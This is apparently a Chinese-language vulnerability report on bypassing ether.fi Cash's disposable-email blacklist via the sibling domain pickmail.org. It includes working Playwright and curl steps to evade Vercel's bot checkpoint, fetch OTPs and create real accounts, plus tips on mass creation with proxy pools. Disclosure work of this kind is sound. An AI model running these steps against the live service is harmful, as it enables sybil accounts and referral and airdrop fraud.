# 生产 ether.fi/app/cash：一次性邮箱黑名单被同供应商兄弟域绕过 → 匿名批量建真实账号（含链上 Safe）

## 结论（一句话）
`POST /app/cash/api/v2/auth/send-email-otp/register-new` 的邮箱黑名单只覆盖 dropmail 服务的
主域子集（dropmail.me / emlhub.com / 10mail.org 等），**同服务的兄弟域 pickmail.org 未收录**，
而该域可由免 captcha 的 dropmail GraphQL 即时建箱。于是匿名走完
发码(201) → 收 6 位 OTP → register/personal(201) 全链，得到**真实生产账号**：
Turnkey 子组织 + Optimism 上的 userSafe + admin 角色 + referralCode + 合法 HttpOnly session。

危害面：无限批量建号（sybil）、推荐返现自撸、活动/空投刷量、给后续 KYC/卡申请面提供
大量可用且"邮箱已验证"的账号基座。策略本意是阻止一次性邮箱注册验证，实际被同供应商域整体绕过。

## 与 dev 侧的关系
同一根因（dev.cash-api 上已单独成条：`etherfi-cashapi-register-disposable-domain-blacklist-bypass`）。
差别只在**生产侧多了一层 Vercel Security Checkpoint PoW**，且鉴权读端点强制
`X-Active-User` 头。生产环境用 curl 直接打 API 一律 429，必须走浏览器。

## 前置条件
1. 能过 Vercel Security Checkpoint 的浏览器上下文：**headed Google Chrome**（不是 headless），
   `--no-proxy-server`，并用 `--host-resolver-rules=MAP www.ether.fi <目标IP>`
   （本机 chrome 内置解析器在无代理时解析不了该域；换成自己的出口 IP 即可）。curl 直连必 429。
2. dropmail.me GraphQL token（由公开的 `meta data-k` 算法现场生成，无需账号、无 captcha；
   算法见 dev 侧条目正文第 1 步）。
3. 无需真实身份 / KYC。

## 复现步骤

### 1. 起浏览器（headed + 自定义解析）
```js
// node + playwright-core，DISPLAY=:118
const browser = await chromium.launch({
  channel: 'chrome', headless: false,
  args: [
    '--no-proxy-server',
    '--host-resolver-rules=MAP www.ether.fi <TARGET_IP>',
    '--ignore-certificate-errors',
    '--disable-blink-features=AutomationControlled',
  ],
});
const page = await browser.newPage({ userAgent: '<常见桌面 UA>' });
await page.goto('https://www.ether.fi/app/cash', { waitUntil: 'domcontentloaded' });
// 等待 title 不再包含 "Security Checkpoint"（PoW 由页面脚本自行完成）
```

### 2. 建一次性收件箱（pickmail.org）
```bash
curl -s -X POST "https://dropmail.me/api/graphql/$TOKEN" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'query=mutation { introduceSession(input:{withAddress:true, domainId:"RG9tYWluOjg5"}){ id addresses{ address restoreKey } } }'
# RG9tYWluOjg5 = base64("Domain:89") = pickmail.org
# => {"data":{"introduceSession":{"id":"U2Vz...","addresses":[{"address":"dynikysikev2@pickmail.org",...}]}}}
```

### 3. 发码（必须在页面内同源 fetch）
```js
await page.evaluate(async (email) => {
  const r = await fetch('/app/cash/api/v2/auth/send-email-otp/register-new', {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email }),
  });
  return [r.status, await r.text()];   // 期望 [201, ""]
}, addr);
```
远端直接 curl 同一路径 → **429**（Checkpoint 拦截），这是最常见的"以为接口不存在"的误判点。

### 4. 取 OTP
```bash
curl -s -X POST "https://dropmail.me/api/graphql/$TOKEN" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'query=query { session(id:"<sid>"){ mails { text headerSubject receivedAt } } }'
# text 内含 "Your verification code is: <6位>"
```

### 5. 注册拿会话
```js
await page.evaluate(async ({email, code}) => {
  const r = await fetch('/app/cash/api/v2/auth/register/personal', {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email, code, termsAccepted: true, marketingAccepted: false }),
  });
  return [r.status, await r.text()];
}, { email: addr, code: otp });
```
判据：`201` + body 形如
```json
{"data":{"id":"<userId>","email":"...","referralCode":"...","personalAccounts":[{"id":"<paId>",
 "role":"admin","tier":"3","turnkeySubOrg":"<uuid>",
 "safe":{"id":"<safeId>","userSafeAddress":"0xd69e1C3B…","chainId":10}}]}}
```
并收到 `Set-Cookie: session_<userId>=<uuid>; HttpOnly; Secure; SameSite=Lax`。

### 6. 回读本号数据（证明是真实可用账号，不是半成品）
```js
await page.evaluate(async (uid) => {
  const h = { 'X-Active-User': uid };
  const me = await (await fetch('/app/cash/api/v2/users/me', { headers: h })).text();
  const sl = await (await fetch(`/app/cash/api/v2/account-safe/<safeId>/spending-limits`, { headers: h })).text();
  return [me, sl];
}, userId);
```
- `users/me` → 200，`isEmailVerified:true`、`kycApproved:false`、`rainReady:false`，email 为刚建的临时邮箱。
- `account-safe/<safeId>/spending-limits` → 200
  `{"data":{"daily":{"limit":100000,"used":0},"monthly":{"limit":1000000,"used":0}}}`。
- 同族 `details / holdings / ltv / credit-tokens / transaction-history` 均 200，说明数据面整体随会话打开。

## 判据 / 失败原因对照
| 现象 | 含义 / 处置 |
|---|---|
| send-email-otp 201 空体 | 域未被黑名单收录，链路成立 |
| send-email-otp 4xx 且错误码 1264 | 该域已被供应商黑名单拦截，换同供应商其它域（先批量对照探测） |
| 直接 curl 429 / HTML 挑战页 | 没过 Vercel Checkpoint；必须 headed chrome + `--no-proxy-server` |
| `401 Session required` | 缺 `X-Active-User` 头 |
| `401 error 1258` | `X-Active-User` 与 Cookie 属主不一致（随机 UUID） |
| `401` 且带 `X-Impersonator` | 该头被显式拒绝，别加 |
| 201 但收不到信 | Mailgun 投递延迟 30–60s，轮询 session；或该域被上游临时拒信 |
| 收码后 register 4xx | OTP 过期/复用了上一封信的码，重新 get otp 再提交（同邮箱重发一次即可） |
| 发码频控 | 生产侧同样有 IP 级限流，批量建号需代理池，但代理一换浏览器上下文也要重建（PoW 绑定会话） |

## 复现环境记录（脱敏）
- 时间：2026-11-10 02:52–02:57 (Asia/Shanghai)，临时账号 `dynikysikev2@pickmail.org`，
  userId `0cd29caa-…`，safeId `707c4ad5-…`，userSafe `0xd69e1C3B…`（chainId 10），会话 Cookie 值 `<REDACTED>`。
- 产物：run3.log（`send_otp 201` / `otp 867935` / `register 201`）、prod_reg_out.json、probe2_out.json。

## 通用教训（可迁移）
1. 按「邮箱供应商」做黑名单时只封主域，等于没封：把该服务对外公布的全部可注册域抓齐，
   逐一探测放行(1248)/拦截(1264)，兄弟域通常是最短绕过路径。
2. 前面挂了 PoW / WAF 的业务 API，不要因为 curl 429 就判定"接口不可测"——
   headed 浏览器过挑战后在**页面内同源 fetch** 是最稳的通道；但会话通常无法导出复用，
   后续所有请求都得在这个上下文里发。
3. 多租户/多身份 API 里出现自定义身份头（如 `X-Active-User`）时，务必分别试
   缺失 / 随机值 / 自己值，用 401 差异确认服务端是否真的做了归属校验。
